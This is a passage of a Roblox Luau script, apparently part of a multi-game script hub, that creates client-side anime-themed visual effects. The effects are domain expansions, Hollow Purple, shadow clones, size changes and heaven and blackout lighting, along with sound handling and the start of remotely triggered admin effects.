	local VOL_BOOST = 3 -- every effect sound is 3x louder (one Roblox Sound caps at 10, extra copies are stacked)

	-- opts: Volume, Pitch, Loop, Time (auto stop after seconds). Returns the Sound (call :Stop() to end early)
	local playSound
	function playSound(key, opts)
		if not soundOn then return nil end
		opts = opts or {}
		local want = (opts.Volume or 1) * soundVolume * VOL_BOOST
		if want > 10 and not opts._extra then
			local extra, n = want - 10, 0
			while extra > 0.5 and n < 2 do
				n += 1
				local o2 = table.clone(opts)
				o2._extra = true
				o2.Volume = math.min(extra, 10) / (soundVolume * VOL_BOOST)
				playSound(key, o2)
				extra -= 10
			end
		end
		local ok, snd = pcall(function()
			local sd = Instance.new("Sound")
			sd.SoundId = SOUNDS[key] or key
			sd.Volume = math.min(want, 10)
			sd.PlaybackSpeed = opts.Pitch or 1
			sd.Looped = opts.Loop or false
			sd.Parent = SoundService
			sd:Play()
			if opts.Loop then
				if opts.Time then
					task.delay(opts.Time, function()
						if sd.Parent then
							tween(sd, 1.2, { Volume = 0 })
							Debris:AddItem(sd, 1.3)
						end
					end)
				end
			else
				sd.Ended:Once(function() sd:Destroy() end)
				Debris:AddItem(sd, opts.Time or 12)
			end
			return sd
		end)
		return ok and snd or nil
	end

	-- Lighting ambience (domain / shrine / heaven / blackout share this, restored automatically) --
	-- Many games rewrite Lighting every frame (day/night cycle etc.), so the values are re-applied
	-- every frame while an ambience is active, and the game's own Sky can be hidden (hideSky).
	local baseLighting
	local ambienceObjs = {}
	local hiddenSkies = {}
	local ambToken = 0
	local ambConn
	local LIGHT_KEYS = { "Brightness", "ClockTime", "Ambient", "OutdoorAmbient", "FogColor", "FogStart", "FogEnd", "ExposureCompensation" }

	local function restoreSkies()
		for _, s in ipairs(hiddenSkies) do
			pcall(function() s.Parent = Lighting end)
		end
		table.clear(hiddenSkies)
	end

	local function stopEnforce()
		if ambConn then
			ambConn:Disconnect()
			ambConn = nil
		end
	end

	local function destroyAmbObjs()
		for _, o in ipairs(ambienceObjs) do
			pcall(function() o:Destroy() end)
		end
		table.clear(ambienceObjs)
	end

	local function clearAmbience(fade)
		stopEnforce()
		destroyAmbObjs()
		restoreSkies()
		if baseLighting then
			local b = baseLighting
			baseLighting = nil
			pcall(tween, Lighting, fade or 1, b)
		end
	end

	local function beginAmbience(props, fade, hideSky)
		fade = fade or 1
		ambToken += 1
		if baseLighting == nil then
			baseLighting = {}
			for _, k in ipairs(LIGHT_KEYS) do
				baseLighting[k] = Lighting[k]
			end
		end
		stopEnforce()
		destroyAmbObjs()
		restoreSkies()
		if hideSky then
			for _, c in ipairs(Lighting:GetChildren()) do
				if c:IsA("Sky") then
					table.insert(hiddenSkies, c)
					c.Parent = nil
				end
			end
		end
		tween(Lighting, fade, props)
		local startAt = os.clock() + fade
		ambConn = RunService.Heartbeat:Connect(function()
			if os.clock() < startAt then return end
			for k, v in pairs(props) do
				pcall(function() Lighting[k] = v end)
			end
		end)
		return ambToken
	end

	local function addLightingObj(class, props)
		local o = Instance.new(class)
		for k, v in pairs(props) do
			o[k] = v
		end
		o.Parent = Lighting
		table.insert(ambienceObjs, o)
		return o
	end

	-- plain black sky (optionally with stars)
	local function addDarkSky(stars)
		return addLightingObj("Sky", {
			SkyboxBk = "", SkyboxDn = "", SkyboxFt = "", SkyboxLf = "", SkyboxRt = "", SkyboxUp = "",
			StarCount = stars or 0, CelestialBodiesShown = false,
		})
	end

	local function endAmbienceAfter(token, seconds)
		task.delay(seconds, function()
			if ambToken == token then
				clearAmbience(1.5)
			end
		end)
	end

	-- 1) GOJO — DOMAIN EXPANSION: INFINITE VOID -----------------------------------------------
	local function gojoDomain(d)
		local hrp = root()
		if not hrp then return notify("Infinite Void", "Character not found", "Error") end
		local dur = math.clamp(tonumber(d) or effectSeconds, 10, 100)
		local center = hrp.Position
		local token = beginAmbience({
			Brightness = 0, ClockTime = 0, Ambient = Color3.new(0, 0, 0),
			OutdoorAmbient = Color3.new(0, 0, 0), FogColor = Color3.new(0, 0, 0),
			FogStart = 0, FogEnd = 700, ExposureCompensation = 0,
		}, 0.6, true)
		addDarkSky(4000)
		addLightingObj("ColorCorrectionEffect", { Saturation = -0.85, Contrast = 0.35, TintColor = Color3.fromRGB(215, 225, 255) })
		addLightingObj("BloomEffect", { Intensity = 1.2, Size = 40, Threshold = 0.8 })

		-- black room made of 6 thin slabs (an inverted sphere mesh was invisible in many games);
		-- their inner faces are visible from inside
		local R = 150
		local walls = {}
		local function wall(offset, size)
			local w = newPart({
				Size = size, Color = Color3.new(0, 0, 0), Material = Enum.Material.SmoothPlastic,
				Position = center + offset, Transparency = 1,
			})
			tween(w, 0.8, { Transparency = 0 })
			table.insert(walls, w)
		end
		wall(Vector3.new(R, 0, 0), Vector3.new(1, R * 2, R * 2))
		wall(Vector3.new(-R, 0, 0), Vector3.new(1, R * 2, R * 2))
		wall(Vector3.new(0, R, 0), Vector3.new(R * 2, 1, R * 2))
		wall(Vector3.new(0, -R, 0), Vector3.new(R * 2, 1, R * 2))
		wall(Vector3.new(0, 0, R), Vector3.new(R * 2, R * 2, 1))
		wall(Vector3.new(0, 0, -R), Vector3.new(R * 2, R * 2, 1))

		local ring = newPart({
			Shape = Enum.PartType.Cylinder, Size = Vector3.new(0.2, 2, 2), Color = Color3.fromRGB(190, 210, 255),
			CFrame = CFrame.new(center - Vector3.new(0, 2.9, 0)) * CFrame.Angles(0, 0, math.rad(90)), Transparency = 0.3,
		})
		tween(ring, 1.2, { Size = Vector3.new(0.2, 60, 60), Transparency = 1 })
		Debris:AddItem(ring, 1.4)

		local stars = {}
		local colors = { Color3.new(1, 1, 1), Color3.fromRGB(150, 190, 255), Color3.fromRGB(200, 150, 255) }
		for i = 1, 140 do
			local dir = Vector3.new(math.random() - 0.5, math.random() - 0.5, math.random() - 0.5)
			if dir.Magnitude < 0.05 then dir = Vector3.new(1, 0, 0) end
			local offset = dir.Unit * math.random(25, 140)
			local s = newPart({
				Size = Vector3.new(0.6, 0.6, math.random(2, 14) / 2 + 0.5),
				Color = colors[math.random(1, #colors)], Position = center + offset,
			})
			table.insert(stars, { part = s, offset = offset })
		end

		runFx(dur, function(t)
			local rot = CFrame.new(center) * CFrame.Angles(t * 0.15, t * 0.25, 0)
			for _, st in ipairs(stars) do
				local p = (rot * CFrame.new(st.offset)).Position
				if (p - center).Magnitude > 0.5 then
					st.part.CFrame = CFrame.lookAt(p, center)
				end
			end
		end, function()
			for _, w in ipairs(walls) do fadeOut(w, 1.2) end
			for _, st in ipairs(stars) do fadeOut(st.part, 1.2) end
		end)
		endAmbienceAfter(token, dur)
		playSound("boom", { Volume = 1, Pitch = 0.6 })
		playSound("bass", { Volume = 0.8, Pitch = 0.5, Loop = true, Time = dur })
		task.delay(0.4, function() playSound("whoosh", { Volume = 0.8, Pitch = 0.4 }) end)
		notify("Domain Expansion", "Infinite Void", "Success")
	end

	-- 2) GOJO — HOLLOW PURPLE ---------------------------------------------------------------------
	local function hollowPurple()
		local hrp = root()
		if not hrp then return notify("Hollow Purple", "Character not found", "Error") end
		local cf = hrp.CFrame
		local origin = cf * CFrame.new(0, 3, -7)

		local function orb(color, size, pos)
			local o = newPart({ Shape = Enum.PartType.Ball, Size = Vector3.new(size, size, size), Color = color, Position = pos })
			local l = Instance.new("PointLight")
			l.Color = color
			l.Range = 35
			l.Brightness = 5
			l.Parent = o
			return o
		end

		playSound("ping", { Volume = 0.9, Pitch = 0.6 })
		playSound("bass", { Volume = 0.7, Pitch = 1.6, Loop = true, Time = 1.8 })
		local blue = orb(Color3.fromRGB(60, 120, 255), 3, (origin * CFrame.new(-9, 0, 0)).Position)
		local red = orb(Color3.fromRGB(255, 40, 40), 3, (origin * CFrame.new(9, 0, 0)).Position)

		runFx(1.8, function(t)
			local a = t / 1.8
			local off = 9 * (1 - a)
			local wob = math.sin(t * 14) * 0.6 * (1 - a)
			blue.Position = (origin * CFrame.new(-off, wob, 0)).Position
			red.Position = (origin * CFrame.new(off, -wob, 0)).Position
			local s = 3 + a * 3
			blue.Size = Vector3.new(s, s, s)
			red.Size = Vector3.new(s, s, s)
		end, function()
			blue:Destroy()
			red:Destroy()

			playSound("boom", { Volume = 1, Pitch = 0.8 })
			playSound("shot", { Volume = 1, Pitch = 0.5 })
			playSound("whoosh", { Volume = 0.8, Pitch = 0.5, Loop = true, Time = 3 })
			local purple = orb(Color3.fromRGB(175, 60, 255), 16, origin.Position)
			local core = newPart({ Shape = Enum.PartType.Ball, Size = Vector3.new(9, 9, 9), Color = Color3.fromRGB(235, 200, 255), Position = origin.Position })

			local ring = newPart({
				Shape = Enum.PartType.Cylinder, Size = Vector3.new(0.5, 4, 4), Color = Color3.fromRGB(190, 110, 255),
				CFrame = origin * CFrame.Angles(0, math.rad(90), 0), Transparency = 0.2,
			})
			tween(ring, 1, { Size = Vector3.new(0.5, 90, 90), Transparency = 1 })
			Debris:AddItem(ring, 1.2)

			local pos = origin.Position
			local dir = cf.LookVector
			local acc = 0
			runFx(3.2, function(t, dt)
				pos += dir * 150 * dt
				purple.Position = pos
				core.Position = pos
				local s = 16 + math.sin(t * 20) * 1.5
				purple.Size = Vector3.new(s, s, s)
				acc += dt
				if acc > 0.03 then
					acc = 0
					local g = newPart({
						Shape = Enum.PartType.Ball, Size = Vector3.new(10, 10, 10),
						Color = Color3.fromRGB(150, 50, 230), Position = pos, Transparency = 0.4,
					})
					tween(g, 0.6, { Transparency = 1, Size = Vector3.new(2, 2, 2) })
					Debris:AddItem(g, 0.7)
				end
			end, function()
				playSound("boom", { Volume = 1, Pitch = 0.5 })
				tween(purple, 0.4, { Size = Vector3.new(60, 60, 60), Transparency = 1 })
				tween(core, 0.4, { Size = Vector3.new(30, 30, 30), Transparency = 1 })
				Debris:AddItem(purple, 0.5)
				Debris:AddItem(core, 0.5)
			end)
		end)
		notify("Hollow Purple", "Technique: Purple", "Success")
	end

	-- 3) SUKUNA — DOMAIN EXPANSION: MALEVOLENT SHRINE -----------------------------------------------
	local function malevolentShrine(d)
		local hrp = root()
		if not hrp then return notify("Malevolent Shrine", "Character not found", "Error") end
		local dur = math.clamp(tonumber(d) or effectSeconds, 10, 100)
		local ground = hrp.Position - Vector3.new(0, 3, 0)
		local token = beginAmbience({
			Brightness = 1, ClockTime = 0, Ambient = Color3.fromRGB(90, 0, 0),
			OutdoorAmbient = Color3.fromRGB(70, 0, 0), FogColor = Color3.fromRGB(60, 0, 0), FogStart = 0, FogEnd = 450,
		}, 0.8, true)
		addDarkSky(0)
		addLightingObj("ColorCorrectionEffect", { Saturation = 0.2, Contrast = 0.2, TintColor = Color3.fromRGB(255, 150, 150) })

		local built = {}
		local function build(size, color, mat, offset)
			local p = newPart({ Size = size, Color = color, Material = mat })
			local target = CFrame.new(ground + offset)
			p.CFrame = target * CFrame.new(0, -70, 0)
			tween(p, 1.4, { CFrame = target }, Enum.EasingStyle.Back)
			table.insert(built, p)
			return p
		end

		playSound("boom", { Volume = 1, Pitch = 0.5 })
		playSound("bass", { Volume = 0.8, Pitch = 0.45, Loop = true, Time = dur })
		task.delay(0.8, function() playSound("unsheath", { Volume = 1, Pitch = 0.6 }) end)
		local dark = Color3.fromRGB(35, 10, 10)
		local wood = Color3.fromRGB(70, 18, 18)
		build(Vector3.new(110, 1, 110), Color3.fromRGB(25, 8, 8), Enum.Material.Slate, Vector3.new(0, 0.1, 0))
		build(Vector3.new(26, 3, 26), dark, Enum.Material.Slate, Vector3.new(0, 1.5, 0))
		for _, c in ipairs({ { -10, -10 }, { 10, -10 }, { -10, 10 }, { 10, 10 } }) do
			build(Vector3.new(2.4, 22, 2.4), wood, Enum.Material.Wood, Vector3.new(c[1], 14, c[2]))
		end
		build(Vector3.new(38, 2, 38), dark, Enum.Material.Slate, Vector3.new(0, 26, 0))
		build(Vector3.new(26, 2, 26), wood, Enum.Material.Slate, Vector3.new(0, 29, 0))
		build(Vector3.new(14, 2, 14), dark, Enum.Material.Slate, Vector3.new(0, 32, 0))
		build(Vector3.new(38.4, 0.4, 38.4), Color3.fromRGB(255, 30, 30), Enum.Material.Neon, Vector3.new(0, 24.8, 0))
		for i = 1, 10 do
			local ang = (i / 10) * math.pi * 2
			build(Vector3.new(3, 40, 3), wood, Enum.Material.Wood, Vector3.new(math.cos(ang) * 48, 21, math.sin(ang) * 48))
		end

		local acc = 0
		runFx(dur, function(t, dt)
			acc += dt
			if acc > 0.04 then
				acc = 0
				local rp = ground + Vector3.new(math.random(-70, 70), math.random(2, 35), math.random(-70, 70))
				local len = math.random(25, 70)
				local col = (math.random() > 0.5) and Color3.new(1, 1, 1) or Color3.fromRGB(255, 40, 40)
				local rot = CFrame.Angles(math.rad(math.random(0, 360)), math.rad(math.random(0, 360)), math.rad(math.random(0, 360)))
				local slash = newPart({ Size = Vector3.new(0.25, 0.25, len), Color = col, CFrame = CFrame.new(rp) * rot })
				if math.random() > 0.45 then
					playSound("slash", { Volume = 0.55, Pitch = 0.8 + math.random() * 0.8 })
				end
				tween(slash, 0.3, { Transparency = 1 })
				Debris:AddItem(slash, 0.4)
			end
		end, function()
			playSound("boom", { Volume = 0.7, Pitch = 0.4 })
			for _, p in ipairs(built) do
				tween(p, 1.2, { Position = p.Position - Vector3.new(0, 70, 0) })
				Debris:AddItem(p, 1.3)
			end
		end)
		endAmbienceAfter(token, dur)
		notify("Domain Expansion", "Malevolent Shrine", "Success")
	end

	-- 4) SHADOW CLONES (clones of YOUR character, they copy your movement/animations) ------------------
	local clones = {}
	local cloneConn
	local spawnToken = 0 -- bumped by clearClones / new spawn so an unfinished batch spawn stops

	local function poof(pos)
		local p = newPart({ Size = Vector3.new(1, 1, 1), Transparency = 1, Position = pos })
		local e = Instance.new("ParticleEmitter")
		e.Texture = "rbxasset://textures/particles/smoke_main.dds"
		e.Color = ColorSequence.new(Color3.fromRGB(200, 200, 200))
		e.Size = NumberSequence.new(4, 8)
		e.Transparency = NumberSequence.new(0.3, 1)
		e.Lifetime = NumberRange.new(0.6, 1)
		e.Speed = NumberRange.new(6, 12)
		e.SpreadAngle = Vector2.new(180, 180)
		e.Rate = 0
		e.Parent = p
		e:Emit(25)
		Debris:AddItem(p, 1.5)
	end

	local function clearClones()
		spawnToken += 1
		if cloneConn then
			cloneConn:Disconnect()
			cloneConn = nil
		end
		if #clones > 0 then playSound("snap", { Volume = 0.8, Pitch = 1.3 }) end
		for i, c in ipairs(clones) do
			if i <= 30 and c.model.Parent then poof(c.model:GetPivot().Position) end
			c.model:Destroy()
		end
		table.clear(clones)
	end

	local cloneWanted = false
	local cloneAmount = 4

	local function relPath(inst, rootInst)
		local names = {}
		local cur = inst
		while cur and cur ~= rootInst do
			table.insert(names, 1, cur.Name)
			cur = cur.Parent
		end
		return table.concat(names, "/")
	end

	local function spawnClones(count)
		clearClones()
		local myToken = spawnToken
		task.spawn(function()
		local char = lp.Character
		local hrp = root()
		if not (char and hrp) then return notify("Shadow Clones", "Character not found", "Error") end

		-- Instance:Clone() skips anything that is not Archivable (many games turn it off),
		-- which gave broken/empty clones. Make everything archivable only while cloning.
		local changed = {}
		if not char.Archivable then
			char.Archivable = true
			table.insert(changed, char)
		end
		for _, d in ipairs(char:GetDescendants()) do
			if not d.Archivable then
				d.Archivable = true
				table.insert(changed, d)
			end
		end

		-- real parts grouped by their path inside the character
		local realByPath = {}
		for _, d in ipairs(char:GetDescendants()) do
			if d:IsA("BasePart") then
				local key = relPath(d, char)
				realByPath[key] = realByPath[key] or {}
				table.insert(realByPath[key], d)
			end
		end

		-- formation: clones are scattered all around (near and far, sunflower pattern), standing on the ground
		local radius = math.clamp(25 + count * 1.5, 25, 320)
		local rayParams = RaycastParams.new()
		rayParams.FilterType = Enum.RaycastFilterType.Exclude
		rayParams.FilterDescendantsInstances = { char, fxFolder }
		local offsets = {}
		for i = 1, count do
			local r = math.max(7, radius * math.sqrt(i / count)) + math.random(-3, 3)
			local ang = i * 2.399963 + math.random() * 0.3
			local off = Vector3.new(math.cos(ang) * r, 0, math.sin(ang) * r)
			local worldPos = hrp.Position + hrp.CFrame:VectorToWorldSpace(off)
			local hit = workspace:Raycast(worldPos + Vector3.new(0, 300, 0), Vector3.new(0, -700, 0), rayParams)
			if hit then
				off = Vector3.new(off.X, (hit.Position.Y + 3) - hrp.Position.Y, off.Z)
			end
			table.insert(offsets, off)
		end

		local made = 0
		local cancelled = false
		for i = 1, count do
			if myToken ~= spawnToken then
				cancelled = true
				break
			end
			if i % 4 == 0 then task.wait() end -- spread the cloning over frames (200 clones would freeze the game)
			local ok, model = pcall(function() return char:Clone() end)
			if ok and model then
				model.Name = "ShadowClone_" .. i
				local cloneParts = {}
				for _, d in ipairs(model:GetDescendants()) do
					if d:IsA("LuaSourceContainer") then
						d:Destroy()
					elseif d:IsA("BasePart") then
						d.Anchored = true
						d.CanCollide = false
						d.CanQuery = false
						d.CanTouch = false
						table.insert(cloneParts, d)
					end
				end
				local hum = model:FindFirstChildOfClass("Humanoid")
				if hum then
					hum.DisplayDistanceType = Enum.HumanoidDisplayDistanceType.None
				end

				local pairsList = {}
				local seen = {}
				for _, cp in ipairs(cloneParts) do
					local key = relPath(cp, model)
					seen[key] = (seen[key] or 0) + 1
					local rp = realByPath[key] and realByPath[key][seen[key]]
					if rp then
						table.insert(pairsList, { real = rp, clone = cp })
					end
				end

				if #pairsList > 0 then
					model.Parent = fxFolder
					table.insert(clones, { model = model, offset = offsets[i], pairs = pairsList })
					if i <= 30 then poof((hrp.CFrame * CFrame.new(offsets[i])).Position) end
					made += 1
				else
					model:Destroy()
				end
			end
		end

		for _, d in ipairs(changed) do
			pcall(function() d.Archivable = false end)
		end

		if cancelled then return end
		if made == 0 then
			return notify("Shadow Clones", "Could not copy your character in this game", "Error")
		end

		local frame = 0
		cloneConn = RunService.Heartbeat:Connect(function()
			local h = root()
			if not h then return end
			frame += 1
			local n = #clones
			local groups = n > 120 and 3 or (n > 50 and 2 or 1) -- many clones: update a share of them each frame
			for idx, c in ipairs(clones) do
				if groups == 1 or (idx + frame) % groups == 0 then
					local target = h.CFrame * CFrame.new(c.offset)
					for _, pr in ipairs(c.pairs) do
						if pr.real.Parent and pr.clone.Parent then
							pr.clone.CFrame = target * h.CFrame:ToObjectSpace(pr.real.CFrame)
						end
					end
				end
			end
		end)
		playSound("snap", { Volume = 1, Pitch = 0.9 })
		playSound("whoosh", { Volume = 0.6, Pitch = 1.4 })
		notify("Shadow Clones", made .. " clones of you summoned", "Success")
		end)
	end

	-- 5) GIANT / TINY ---------------------------------------------------------------------------------
	local SCALE_NAMES = { "BodyHeightScale", "BodyWidthScale", "BodyDepthScale", "HeadScale" }
	local origScale

	local function setScale(mult)
		local char = lp.Character
		local hum = char and char:FindFirstChildOfClass("Humanoid")
		if not hum then return notify("Size", "Character not found", "Error") end
		if hum.RigType ~= Enum.HumanoidRigType.R15 then
			return notify("Size", "Only works on R15 avatars (this one is R6)", "Warning")
		end
		if not origScale then
			origScale = {}
			for _, n in ipairs(SCALE_NAMES) do
				local v = hum:FindFirstChild(n)
				if not v then
					-- some games delete these values; create them so scaling still works
					v = Instance.new("NumberValue")
					v.Name = n
					v.Value = 1
					v.Parent = hum
				end
				origScale[n] = v.Value
			end
		end
		for n, base in pairs(origScale) do
			local v = hum:FindFirstChild(n)
			if v then v.Value = base * mult end
		end
		if mult > 1 then
			playSound("bass", { Volume = 1.5, Pitch = 0.5 })
			playSound("boom", { Volume = 1.2, Pitch = 0.6 })
		elseif mult < 1 then
			playSound("ping", { Volume = 1.2, Pitch = 1.8 })
			playSound("snap", { Volume = 1, Pitch = 1.5 })
		else
			playSound("whoosh", { Volume = 0.8, Pitch = 1.2 })
		end
	end

	lp.CharacterAdded:Connect(function()
		origScale = nil
		clearClones()
		if cloneWanted then
			task.delay(2, function()
				if cloneWanted and root() then spawnClones(cloneAmount) end
			end)
		end
	end)

	-- 6) HEAVEN ------------------------------------------------------------------------------------------
	local heavenObjs = {}
	local heavenSnd
	local heavenActive = false

	local function heavenOff()
		heavenActive = false
		if heavenSnd then
			local sd = heavenSnd
			heavenSnd = nil
			pcall(function()
				tween(sd, 1, { Volume = 0 })
				Debris:AddItem(sd, 1.1)
			end)
		end
		for _, o in ipairs(heavenObjs) do
			pcall(function() o:Destroy() end)
		end
		table.clear(heavenObjs)
		clearAmbience(1.5)
	end

	local function heavenOn()
		if heavenActive then return end
		heavenActive = true
		playSound("victory", { Volume = 0.9, Pitch = 0.85 })
		heavenSnd = playSound("ping", { Volume = 0.35, Pitch = 0.5, Loop = true })
		beginAmbience({
			Brightness = 4, ClockTime = 13, Ambient = Color3.fromRGB(255, 240, 200),
			OutdoorAmbient = Color3.fromRGB(255, 235, 190), FogColor = Color3.fromRGB(255, 245, 220),
			FogStart = 100, FogEnd = 1200, ExposureCompensation = 0.4,
		}, 1.5)
		addLightingObj("ColorCorrectionEffect", { Saturation = 0.15, Contrast = 0.05, TintColor = Color3.fromRGB(255, 240, 210) })
		addLightingObj("BloomEffect", { Intensity = 1.1, Size = 30, Threshold = 0.9 })
		addLightingObj("SunRaysEffect", { Intensity = 0.35, Spread = 0.9 })

		local hrp = root()
		if hrp then
			local halo = newPart({
				Shape = Enum.PartType.Cylinder, Size = Vector3.new(0.25, 3, 3),
				Color = Color3.fromRGB(255, 225, 120), Anchored = true,
			})
			table.insert(heavenObjs, halo)
			local sky = newPart({ Size = Vector3.new(80, 1, 80), Transparency = 1, Anchored = true })
			local e = Instance.new("ParticleEmitter")
			e.Texture = "rbxasset://textures/particles/sparkles_main.dds"
			e.Color = ColorSequence.new(Color3.fromRGB(255, 240, 170))
			e.Size = NumberSequence.new(0.6, 0.2)
			e.Lifetime = NumberRange.new(12, 16)
			e.Speed = NumberRange.new(2, 5)
			e.Rate = 40
			e.Acceleration = Vector3.new(0, -2, 0)
			e.LightEmission = 1
			e.EmissionDirection = Enum.NormalId.Bottom
			e.Shape = Enum.ParticleEmitterShape.Box
			e.ShapeStyle = Enum.ParticleEmitterShapeStyle.Volume
			e.Parent = sky
			table.insert(heavenObjs, sky)
			local conn
			conn = RunService.Heartbeat:Connect(function()
				local h = root()
				if not heavenActive or not h or not halo.Parent then
					conn:Disconnect()
					return
				end
				halo.CFrame = h.CFrame * CFrame.new(0, 3.4, 0) * CFrame.Angles(0, 0, math.rad(90))
				sky.CFrame = CFrame.new(h.Position + Vector3.new(0, 40, 0))
			end)
			table.insert(heavenObjs, { Destroy = function() conn:Disconnect() end })
		end
	end

	-- 7) BLACKOUT -------------------------------------------------------------------------------------------
	local blackoutLight
	local blackoutSnd
	local blackoutActive = false

	local function blackoutOn()
		if blackoutActive then return end
		blackoutActive = true
		playSound("button", { Volume = 1, Pitch = 0.5 })
		playSound("boom", { Volume = 0.5, Pitch = 0.4 })
		blackoutSnd = playSound("bass", { Volume = 0.45, Pitch = 0.35, Loop = true })
		beginAmbience({
			Brightness = 0, ClockTime = 0, Ambient = Color3.new(0, 0, 0), OutdoorAmbient = Color3.new(0, 0, 0),
			FogColor = Color3.new(0, 0, 0), FogStart = 0, FogEnd = 160, ExposureCompensation = -1,
		}, 0.4, true)
		addDarkSky(0)
		addLightingObj("ColorCorrectionEffect", { Brightness = -0.1, Contrast = 0.15 })
		local hrp = root()
		if hrp then
			blackoutLight = Instance.new("PointLight")
			blackoutLight.Range = 14
			blackoutLight.Brightness = 1.2
			blackoutLight.Color = Color3.fromRGB(255, 240, 220)
			blackoutLight.Parent = hrp
		end
	end

	local function blackoutOff()
		if not blackoutActive then return end
		blackoutActive = false
		playSound("button", { Volume = 1, Pitch = 1 })
		if blackoutSnd then
			local sd = blackoutSnd
			blackoutSnd = nil
			pcall(function()
				tween(sd, 0.8, { Volume = 0 })
				Debris:AddItem(sd, 0.9)
			end)
		end
		if blackoutLight then
			blackoutLight:Destroy()
			blackoutLight = nil
		end
		clearAmbience(1)
	end

	-- 8) KAMUI (spiral dimension: vortex + you turn intangible for a few seconds) ----------------------------

	-- UI --------------------------------------------------------------------------------------------------------------
	FX:CreateLabel({ Text = "Visual effects — only you can see them" })
	FX:CreateSlider({
		Name = "My Effect Time",
		Description = "How long your effects last (10-100 seconds)",
		Min = 10, Max = 100, Step = 1, Decimals = 0, Default = 15, Suffix = "s", Flag = "fxTime",
		Callback = function(v) effectSeconds = math.clamp(math.floor(tonumber(v) or 15), 10, 100) end,
	})
	FX:CreateToggle({
		Name = "Effect Sounds",
		Description = "Play sounds with every effect",
		Flag = "fxSoundOn",
		Default = true,
		Callback = function(state) soundOn = state end,
	})
	FX:CreateSlider({
		Name = "Sound Volume",
		Min = 0, Max = 2, Step = 0.1, Decimals = 1, Default = 1, Suffix = "x", Flag = "fxSoundVol",
		Callback = function(v) soundVolume = v end,
	})

	FX:CreateSection({ Text = "Gojo" })
	FX:CreateButton({ Name = "Domain Expansion: Infinite Void", Description = "Black void with stars around you", ButtonText = "Cast", Callback = function() gojoDomain() end })
	FX:CreateButton({ Name = "Hollow Purple", Description = "Blue + Red merge into Purple and fire forward", ButtonText = "Fire", Callback = hollowPurple })

	FX:CreateSection({ Text = "Sukuna" })
	FX:CreateButton({ Name = "Domain Expansion: Malevolent Shrine", Description = "Shrine rises with endless slashes", ButtonText = "Cast", Callback = function() malevolentShrine() end })

	FX:CreateSection({ Text = "Shadow Clones (your own character)" })
	local cloneDebounce = 0
	FX:CreateSlider({
		Name = "Clone Amount", Description = "1-200 clones, spread all around you", Min = 1, Max = 200, Step = 1, Default = 4, Flag = "fxCloneCount",
		Callback = function(v)
			cloneAmount = math.clamp(math.floor(tonumber(v) or 4), 1, 200)
			if cloneWanted then
				cloneDebounce += 1
				local mine = cloneDebounce
				task.delay(0.7, function()
					if mine == cloneDebounce and cloneWanted then spawnClones(cloneAmount) end
				end)
			end
		end,
	})
	FX:CreateToggle({
		Name = "Shadow Clones",
		Description = "Clones of YOU that copy your movement",
		Default = false,
		Callback = function(state)
			cloneWanted = state
			if state then
				spawnClones(cloneAmount)
				autoOff("clones", function()
					cloneWanted = false
					clearClones()
					setView("Shadow Clones", false)
				end)
			else
				cancelAuto("clones")
				clearClones()
			end
		end,
	})

	FX:CreateSection({ Text = "Size" })
	FX:CreateDropdown({
		Name = "Body Size",
		Options = { "Normal", "Giant", "Tiny" },
		Default = "Normal",
		Callback = function(value)
			if value == "Giant" then
				playSound("boom", { Volume = 1, Pitch = 0.5 })
				playSound("bass", { Volume = 0.8, Pitch = 0.4, Time = 2 })
				setScale(4)
				autoOff("size", function() setScale(1); setView("Body Size", "Normal") end)
			elseif value == "Tiny" then
				playSound("ping", { Volume = 0.9, Pitch = 2 })
				playSound("whoosh", { Volume = 0.6, Pitch = 2 })
				setScale(0.4)
				autoOff("size", function() setScale(1); setView("Body Size", "Normal") end)
			else
				cancelAuto("size")
				playSound("snap", { Volume = 0.8 })
				setScale(1)
			end
		end,
	})

	FX:CreateSection({ Text = "World" })
	FX:CreateToggle({ Name = "Heaven", Description = "Golden sky, halo and falling light", Default = false, Callback = function(s)
		if s then
			heavenOn()
			autoOff("heaven", function() heavenOff(); setView("Heaven", false) end)
		else
			cancelAuto("heaven")
			heavenOff()
		end
	end })
	FX:CreateToggle({ Name = "Blackout", Description = "Everything goes dark", Default = false, Callback = function(s)
		if s then
			blackoutOn()
			autoOff("blackout", function() blackoutOff(); setView("Blackout", false) end)
		else
			cancelAuto("blackout")
			blackoutOff()
		end
	end })


	-- ==============================================================================================
	-- REMOTE (ADMIN) EFFECTS: run on THIS client when a staff member fires them from the Admin panel.
	-- Library.RunRemoteFx(kind, data) is called by the "xfx" command in ADMIN COMMANDS.
	-- ==============================================================================================
	local adminClones = {}
	local adminCloneConn
	local fxTokens = {}

	local function later(group, sec, fn)
		fxTokens[group] = (fxTokens[group] or 0) + 1
		local mine = fxTokens[group]
		task.delay(sec, function()
			if fxTokens[group] == mine then
				pcall(fn)
			end
		end)
	end

	local function clearAdminClones()
		if adminCloneConn then
			adminCloneConn:Disconnect()
			adminCloneConn = nil
		end
		for _, m in ipairs(adminClones) do
			if m.Parent then
				poof(m:GetPivot().Position)
			end
			m:Destroy()
		end
		table.clear(adminClones)
	end

	-- Clones of the ADMIN (the sender) that stand in a circle around the target
	local function senderClones(uid, count, sec)
		clearAdminClones()
		uid = tonumber(uid)
		if not uid then return end
		count = math.clamp(math.floor(tonumber(count) or 6), 1, 8)
		local okM, base = pcall(function()
			return Players:CreateHumanoidModelFromUserId(uid)
		end)
		if not (okM and base) then return end
		if not root() then
			base:Destroy()
			return
		end

		for i = 1, count do
			local model = base:Clone()
			model.Name = "AdminClone_" .. i
			for _, d in ipairs(model:GetDescendants()) do
				if d:IsA("LuaSourceContainer") then
					d:Destroy()
				elseif d:IsA("BasePart") then
					d.Anchored = true
					d.CanCollide = false
					d.CanQuery = false
					d.CanTouch = false
				end
			end
			local hum = model:FindFirstChildOfClass("Humanoid")
			if hum then
				hum.DisplayDistanceType = Enum.HumanoidDisplayDistanceType.None
			end
			model.Parent = fxFolder
			table.insert(adminClones, model)
		end
		base:Destroy()

		playSound("snap", { Volume = 1, Pitch = 0.9 })
		playSound("whoosh", { Volume = 0.6, Pitch = 1.4 })

		local t0 = os.clock()
		adminCloneConn = RunService.Heartbeat:Connect(function()
			local h = root()
			if not h then return end
			local spin = (os.clock() - t0) * 0.5
			for i, m in ipairs(adminClones) do
				local a = spin + (i / #adminClones) * math.pi * 2
				local pos = h.Position + Vector3.new(math.cos(a) * 9, 0, math.sin(a) * 9)
				m:PivotTo(CFrame.lookAt(pos, Vector3.new(h.Position.X, pos.Y, h.Position.Z)))
			end
		end)
		for _, m in ipairs(adminClones) do
			poof(m:GetPivot().Position)
		end
		later("clones", sec, clearAdminClones)
	end

	local function lightningBolt(topPos, hitPos, width)
		local segs = 10
